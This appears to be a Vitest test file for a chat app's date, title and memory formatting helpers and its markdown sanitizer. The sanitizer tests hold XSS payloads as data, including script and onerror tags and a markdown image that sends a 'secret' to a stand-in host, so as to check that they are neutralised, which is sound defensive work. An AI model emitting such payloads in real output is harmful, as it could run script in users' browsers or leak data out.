import { describe, expect, it } from 'vitest';
import { age, fitOf, memoryGb, seconds, timeLeft, titleFrom } from '../../src/lib/format.ts';
import { toHtml } from '../../src/lib/markdown.ts';

describe('format', () => {
  it('groups chats by calendar day, not by 24 hours', () => {
    const now = new Date(2026, 11, 25, 0, 30).getTime();
    expect(age(now - 60_000, now)).toBe('today');
    expect(age(now - 3_600_000, now)).toBe('yesterday');
    expect(age(now - 30 * 3_600_000, now)).toBe('older');
  });
  it('cuts long titles at a word', () => {
    expect(titleFrom('Explain how the borrow checker works in Rust please')).toBe('Explain how the borrow checker works in…');
    expect(titleFrom('x'.repeat(60))).toBe(`${'x'.repeat(42)}…`);
  });
  it('shows a 4 GB card as 4.0', () => { expect(memoryGb(4_294_967_296)).toBe('4.0'); });
  it('compares a model with the memory', () => {
    const gb = 1024 ** 3;
    // The second is Qwen3.5 4B with its vision part, of which 23 of 33 layers were on a card of 4 GB.
    expect([2.2, 2.94, 5, 40].map((n) => fitOf(n * gb, 4 * gb, 16 * gb))).toEqual(['gpu', 'split', 'split', 'none']);
  });
  it('tells the time left', () => {
    expect(timeLeft(2e9, 0)).toBeNull();
    expect(timeLeft(2e9, 5e6)).toEqual({ hours: 0, minutes: 7 });
    expect(timeLeft(40e9, 5e6)).toEqual({ hours: 2, minutes: 14 });
    expect(timeLeft(1e6, 5e6)).toEqual({ hours: 0, minutes: 1 });
  });
  it('rounds seconds', () => { expect(seconds(300)).toBe('under 1 s'); expect(seconds(3200)).toBe('3 s'); });
});

describe('toHtml', () => {
  it('formats code and lists', () => { expect(toHtml('- `a`')).toContain('<li><code>a</code></li>'); });
  it.each(['<img src=x onerror=alert(1)>', '![x](https://evil.test/leak?q=secret)', '<script>alert(1)</script>',
    '[x](javascript:alert(1))', '<iframe src="https://evil.test"></iframe>', '<p style="background:url(https://evil.test)">a</p>'])(
    'makes %s harmless', (bad) => {
      const html = toHtml(bad);
      expect(html).not.toMatch(/<img|<script|<iframe|javascript:|onerror|style=/i);
    });
  it('opens links outside the app', () => { expect(toHtml('[a](https://a.test)')).toContain('rel="noopener noreferrer"'); });
});
